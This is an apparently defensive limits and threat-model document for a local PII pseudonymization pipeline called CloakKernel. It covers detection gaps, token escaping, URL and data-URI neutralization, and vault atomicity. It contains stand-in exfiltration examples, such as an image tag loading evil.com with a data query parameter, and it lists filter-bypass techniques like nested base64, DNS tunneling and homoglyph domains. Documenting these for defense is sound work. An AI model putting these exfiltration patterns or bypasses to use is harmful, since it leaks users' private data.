# CloakKernel Privacy Pipeline Limits

**Document Purpose:** Honest disclosure of data-minimization boundaries, technical limits, and explicit non-guarantees for the CloakKernel v2.1 privacy pipeline.

**Last Updated:** A-01 Privacy Pipeline Freeze (Stage 1)

---

## 1. Fundamental Limitation: Pseudonymization is NOT Anonymization

CloakKernel performs **local data minimization through pseudonymization**, not formal anonymization per GDPR Article 4(5) or statistical disclosure control standards.

### What CloakKernel Does

- **Exact-match replacement:** Deterministic placeholder minting for recognized PII (names, emails, account numbers, etc.)
- **Context preservation:** Placeholders maintain referential integrity within a session
- **Reversibility:** Authorized restoration recovers original values via encrypted vault
- **Bounded protection:** Defense against casual observation and direct enumeration

### What CloakKernel Does NOT Do

- **Statistical anonymization:** No k-anonymity, l-diversity, or differential privacy guarantees
- **Inference protection:** Attackers with auxiliary data or domain knowledge may re-identify subjects through:
  - Temporal patterns (transaction timestamps, activity sequences)
  - Aggregate statistics (count queries, group-by operations)
  - Structural relationships (graph topology, communication patterns)
  - Domain-specific context (medical billing codes, geographic proximity)
- **Semantic obfuscation:** Placeholders preserve entity types (e.g., `[ACCT_1]` signals "account number"), leaking categorical information
- **Free-text redaction:** Surrounding prose, writing style, and contextual clues remain intact

### Appropriate Use Cases

✅ **Valid:**
- Desktop agent protecting user PII during local tool execution
- Audit log sanitization for debugging/support
- Developer testing with production-like data
- Compliance logging with credential minimization

❌ **Invalid:**
- Public dataset release
- Cross-organization data sharing without additional controls
- Adversarial privacy guarantees (formal threat models)
- Regulatory "anonymized data" exemptions without legal review

---

## 2. Exact-Match Detection Boundaries

### Covered Entities (High Confidence)

CloakKernel's built-in detectors provide reliable exact-match detection for:

- **Financial identifiers:** Payment cards (Luhn check), Indian bank accounts (IFSC/account), PAN, Aadhaar (Verhoeff checksum)
- **Contact information:** Email addresses (RFC-compliant), phone numbers (E.164, Indian mobile patterns)
- **Structured secrets:** API keys (GitHub, AWS, Stripe), bearer tokens, cryptographic material
- **Gazetteer entries:** User-provided names, addresses, organization names (exact string match)

### Limited or No Coverage

| Entity Class | Limitation |
| --- | --- |
| **Free-text names** | No built-in NLP/NER; requires optional Presidio/spaCy integration or manual gazetteer entries |
| **Addresses** | Structured address fields (via field policy) only; no free-text address parsing |
| **Medical identifiers** | Only explicitly registered medical record numbers; no diagnosis/procedure code recognition |
| **Obfuscated data** | Base64-encoded PII, hex strings, custom encodings bypass detection |
| **Language-specific** | Detector patterns optimized for English/Indian context; limited international coverage |
| **Colloquial references** | Nicknames, abbreviations, typos require explicit gazetteer aliases |

### False Negatives (Missed PII)

- **Typographical variations:** "acct# 12345" vs. "account 12345" (detector exact-match only)
- **Semantic equivalents:** "last four: 1234" (card PAN) vs. full card number
- **Contextual PII:** "the patient in bed 3" (indirect identifier)
- **Homoglyphs:** Visually similar Unicode characters (e.g., Cyrillic 'а' vs. Latin 'a')

### False Positives (Over-Masking)

- **Synthetic/example data:** Explicitly flagged example

 credentials may still trigger detectors
- **Domain-specific numeric formats:** Longitude/latitude, ISBNs, tracking numbers matching card Luhn
- **Short numeric sequences:** 10-digit phone false-positives from account IDs

**Mitigation:** Field-level policies (`server.tool.arg_name: withhold`) override heuristic detectors for known safe/unsafe paths.

---

## 3. Split and Obfuscated Data URI Protections (A-01)

### Guarantees

✅ **Protected against:**
- Direct `data:` URIs in string values
- Unicode normalization bypass (NFKC-normalized checks)
- ASCII control character bypass (tab, LF, CR stripping)
- Markdown escape bypass (`\d\a\t\a\:` unescaping)
- HTML entity bypass (`&data;`, `&#100;ata:`)

### Remaining Gaps

⚠️ **Not protected:**
- **Multi-step encoding chains:** Base64-wrapped data URI inside JSON string inside another base64 layer
- **Application-layer construction:** Downstream tool assembling `"data" + ":" + payload` from separate args
- **Non-HTTP exfiltration:** DNS tunneling, ICMP payload, timing channels
- **External resource loading:** `file://`, `ftp://`, or custom URL schemes (blocked or logged but not content-inspected)

---

## 4. Literal Handle Token Escaping (A-01)

### Attack Scenario

Attacker plants text like `"[ACCT_1]"` in untrusted input hoping:
1. Cloak engine treats it as a vault-issued placeholder
2. Restoration phase leaks real data for handle `[ACCT_1]`

### Defense (A-01)

- All handle-shaped tokens `[TYPE_N]` in **untrusted text** are escaped to `\escaped\[TYPE_N]` **before** vault minting
- Real vault placeholders issued **after** escaping cannot collide with attacker-planted tokens
- Tripwire verification rejects restored output containing unescaped attacker handles

**Integration Point:**

Escaping must be applied by the **gateway/dispatcher** (Dev B, Task B-04) before passing tool results to the cloak engine:

```python
# Gateway pseudocode (B-04)
tool_result = await downstream_mcp_server.call_tool(...)

if tool_result.integrity == Integrity.UNTRUSTED:
    # Escape handle-shaped tokens in result content
    for content_block in tool_result.content:
        if content_block.type == "text":
            content_block.text = cloak_engine.escape_untrusted_text(content_block.text)

cloaked = cloak_engine.cloak(tool_result, ...)
```

**CloakEngine API:**

```python
def escape_untrusted_text(self, text: str) -> str:
    """
    Escape literal handle-shaped tokens in untrusted text before cloaking.
    
    Should be called by gateway/dispatcher on tool results with
    Integrity.UNTRUSTED before passing to cloak().
    """
```

### Limitation

- Escaping applies to **outgoing tool args/results only**, not to vault-internal lookups
- If attacker controls **vault write path** (e.g., compromised `mint_or_reuse` caller), escaping is bypassed
- Defense assumes vault integrity and authenticated restoration checks
- **Gateway integration required:** A-01 provides the escaping primitive; B-04 must call it

---

## 5. Markdown and External URL Neutralization (A-01)

### For `Integrity.UNTRUSTED` Sources

- **Markdown images** `![alt](url)` → Replaced with `[image removed: url]`
- **External URLs** `https://evil.com/...` → Wrapped as `[external-url: https://evil.com/...]`

### Rationale

- **Exfiltration risk:** Image URLs can embed secrets in query params (`?data=[ACCT_1]`)
- **Social engineering:** Misleading link text (`[Click here](http://evil.com)`)
- **UI rendering attacks:** Auto-loading resources in Control Room preview

### Not Neutralized

- **Trusted user content:** `Integrity.TRUSTED_USER` preserves markdown as-is
- **Non-HTTP schemes:** `ftp://`, `file://`, custom schemes logged but not rewritten
- **Embedded scripts:** Control Room is plain-text preview (no JavaScript execution)

---

## 6. Multimodal Content Policy (A-01)

### Default: `content_policy: withhold_non_text`

- **Image/audio/video content:** Replaced with `[Withheld: unsupported media or binary content]`
- **Binary blobs:** Rejected (fail-closed `PrivacyPipelineError`)
- **Data URIs:** Allowed only for safe MIME types (`text/plain`, `application/json`) under size limit (16 KB)

### Explicit Override: `content_policy: allow_media`

- Tool binding must explicitly declare media support
- Media payloads pass through content filter but:
  - Are **not** scanned for embedded PII (no OCR, speech-to-text, or image analysis)
  - Tripwire verification treats media as opaque blobs
  - Control Room preview shows `[binary content]` placeholder

### Not Covered

- **Steganography:** Hidden PII in image/audio LSBs
- **Encoded text in images:** OCR would require external vision model (future optional integration)
- **Audio transcripts:** Speech-to-text pipeline not in Core MVP

---

## 7. Plan vs. Commit Atomicity (A-01 Partial, A-02 Full)

### Current Implementation (A-01)

**Partial Atomicity:** A-01 establishes the foundation for atomic vault operations:

1. **Analysis Phase (Read-Only):**
   - Content filtering and validation
   - PII detection via scanners (gazetteer, detectors)
   - Field policy evaluation
   - Pre-mint validation (dry-run checks)

2. **Minting Phase (Vault Writes):**
   - Vault writes happen during tree traversal (`_scan_tree`)
   - If traversal fails partway, partial vault state may exist
   - Exception handling returns `Withheld` but doesn't rollback vault

**Prevents:**
- Malformed input from reaching vault (validation rejects before minting)
- Policy violations from triggering mints (pre-checks in analysis phase)

**Limitation (Addressed in A-02):**
- Vault mutations during `_scan_tree` are not transactional
- Mid-traversal exceptions may leave orphaned placeholders
- Vault lacks transaction/rollback primitives

### Full Atomicity (A-02 - Vault v2.1)

**A-02 Vault refactor will provide:**

1. **Transaction Primitives:**
   - `vault.begin_transaction()`: Start atomic session
   - `vault.preview_mint(...)`: Dry-run minting (no DB writes)
   - `vault.commit_transaction()`: Atomic batch commit
   - `vault.rollback_transaction()`: Discard on error

2. **Two-Phase Cloak:**
   - **Phase 1 (Plan):** All analysis + dry-run preview_mint → `MintPlan`
   - **Phase 2 (Commit):** Atomic `commit_mints(plan)` or fail-closed `Withheld`

3. **Guarantee:**
   - Zero vault mutations if cloaking fails at any point
   - Full rollback on exception
   - No orphaned placeholders

### Why Deferred to A-02?

- **Vault transaction support required:** Current `VaultStorage` (SQLite) lacks BEGIN/COMMIT/ROLLBACK for mint operations
- **Complexity isolation:** Vault refactor (A-02) includes envelope encryption, session handles, and key rotation
- **Correctness before atomicity:** A-01 establishes escaping, normalization, and policy boundaries first

### Current Workaround

A-01 provides **best-effort atomicity**:
- Pre-validation catches most errors before minting
- Vault purge operations can clean orphaned placeholders
- Risk is low for typical use (most failures are upfront validation, not mid-traversal)

---

## 8. Free-Text NER Limits

### No Built-In Named Entity Recognition

CloakKernel Core MVP does **not** include:
- Transformer-based NER models (Presidio, spaCy, Flair)
- Torch/HuggingFace dependencies
- Cloud NER API calls

### Why?

- **Adversarial brittleness:** State-of-art NER models have 10-30% error rates; adversarial inputs can induce bypass
- **Latency/resource cost:** 200ms+ per NER pass; unacceptable for interactive tool chains
- **Determinism:** Non-deterministic NER undermines tripwire verification and policy auditability

### Optional Integration Path (Post-MVP)

**Planned for v1.1 (Phase 13):**
- Pluggable `NERScanner` protocol
- Off-process NER server (avoid main event loop blocking)
- Explicit "low-confidence detection" tier (require manual review)

**Current workaround:**
- Explicit gazetteer entries for known entity values
- Field-level policies for structured fields (`arg.name: mask_always`)
- Pre-processing pass with external NER tool → populate gazetteer

---

## 9. Homoglyph and Confusable Detection

### Current Defense: NFKC Normalization Only

- Unicode compatibility normalization (`NFKC`) converts some confusables (e.g., `ﬁ` → `fi`)
- **Does not** detect:
  - Cyrillic/Greek homoglyphs (`е` vs. `e`, `о` vs. `o`)
  - Intentional confusable attacks (`раypal.com` with Cyrillic 'а')
  - Zero-width characters or bidi overrides

### Egress Destination Homoglyph Warnings (A-04)

**PolicyPort** (Task A-04) will add:
- IDNA punycode normalization for domain names
- `HOMOGLYPH_WARNING` flag for suspicious domains
- Comparison against `trusted_contacts` allowlist

### Not Covered

- **Text body homoglyphs:** E.g., attacker plants `"еmail@еxample.com"` (Cyrillic 'е') hoping to bypass email detector
- **Mitigation:** Gazetteer uses Unicode grapheme clusters; NFKC pre-normalization

catches some cases

---

## 10. Rate Limits and Resource Budgets

### Per-Operation Limits (Tripwire)

| Resource | Default Limit | Exceeded Behavior |
| --- | --- | --- |
| Tree nodes | 100,000 | `PrivacyPipelineError` (fail-closed) |
| Scan characters | 10 MB | `PrivacyPipelineError` |
| Entities minted | 10,000 | `PrivacyPipelineError` |
| Regex steps | 1,000,000 | `PrivacyPipelineError` |

### Why Budgets Matter

- **ReDoS prevention:** Attacker-crafted regex patterns can cause exponential backtracking
- **Memory exhaustion:** Deeply nested JSON or large text payloads
- **Vault flooding:** Minting millions of unique placeholders (DoS)

### Tuning

- Budgets are **per-cloak-pass**, not per-session
- Increase limits in `CloakEngine` constructor for batch workflows
- Budgets reset on retry (tripwire recloak counts separately)

---

## 11. Vault Rotation and Historical Date Consistency

### Limitation: Historical Dates Pinned to Vault Generation

- `DATE` entity placeholders (`[DATE_1]`) are minted relative to the **current vault generation**
- **After vault rotation/purge**, the same date string may mint a **different placeholder**
- **Impact:** Cross-generation audit trail analysis may lose date correlation

### Mitigation

- Vault exports include generation metadata
- Policy: Rotate vault only during maintenance windows (not mid-session)
- Planned enhancement (v1.1): Date canonicalization tied to calendar year, not vault generation

---

## 12. Control Room Preview Escape Limits

### Plain-Text Preview Only

- Control Room hydrated preview is **plain text** (no markdown rendering, HTML, or JavaScript)
- Escaping applied: `&`, `<`, `>`, `"`, `'` → HTML entities
- **Not protected:** Terminal escape codes, ANSI color sequences (if operator uses `tail -f` on logs)

### Why No Rich Preview?

- **XSS risk:** Markdown/HTML rendering in Control Room UI could execute attacker scripts
- **Exfiltration:** External resource loading (`<img src="http://evil.com?data=...">`)
- **Complexity:** Sandboxed rendering adds attack surface

### Safe Display Guarantees

✅ Control Room UI will not:
- Execute JavaScript from hydrated args
- Auto-load external images/fonts/CSS
- Interpret terminal escape codes as formatting

❌ Control Room UI does **not** prevent:
- Social engineering through misleading plain text
- Operator copying-and-pasting malicious commands from preview
- Timing inference from preview rendering delays

---

## 13. Known Non-Goals (Explicit Out-of-Scope)

| Threat Model | Why Out of Scope |
| --- | --- |
| **Covert channels** | Timing, cache side-channels, power analysis | Not addressable at application layer |
| **Malicious tool servers** | Compromised MCP server returning poisoned schemas | Pinning (A-03) + operator review; full isolation requires OS sandbox (B-09) |
| **Kernel/hypervisor compromise** | Root access, VM escape | Requires host-level security controls (TPM, Secure Boot) |
| **Operator social engineering** | Attacker convinces operator to approve malicious action | Human factor; Control Room provides context, not decision |
| **Regulatory compliance guarantees** | GDPR, HIPAA, CCPA legal sufficiency | CloakKernel is a technical control; legal review required |

---

## 14. Recommended Complementary Controls

CloakKernel privacy pipeline is **one layer** in a defense-in-depth strategy. Recommended additional controls:

1. **Network isolation:** Firewall downstream tool servers; block unexpected egress
2. **Principle of least privilege:** Limit file/DB access scope per tool binding
3. **Audit log monitoring:** Alert on `HARD_DENY`, `UNCERTAIN`, or high-approval-rate patterns
4. **Periodic vault purge:** Rotate keys and expire old placeholders per data retention policy
5. **Operator training:** Control Room approval workflows; recognize social engineering
6. **External NER preprocessing:** Optional Presidio/spaCy scan → populate gazetteer before cloaking
7. **Homoglyph detection:** External confusables library → flag suspicious domains/emails

---

## 15. Reporting Limitations and Bypass Techniques

**Responsible disclosure:**
- Security issues: `security@cloakkernel.dev` (not yet active in MVP)
- PII detection gaps: GitHub Issues with **synthetic examples only** (no real PII)
- Documentation corrections: Pull requests to `docs/LIMITS.md`

**What to report:**
- Demonstrated bypass of stated guarantees (escaping, data URI filtering, vault isolation)
- ReDoS or resource exhaustion in built-in detectors
- Handle collision or vault corruption scenarios

**What not to report:**
- NER false negatives (expected; use gazetteer)
- Adversarial inference attacks (non-goal; see §13)
- Feature requests (use GitHub Discussions)

---

## Document Maintenance

- **Updated:** Each Stage 1-5 task completion
- **Owned by:** Dev A
- **Review cadence:** Before each Integration Gate (C-01, C-02, C-03)
- **Freeze:** `v1.0.0` release (C-05) locks this document until v1.1

**Next update:** A-02 (Vault v2.1) will add envelope encryption and session handle limits.
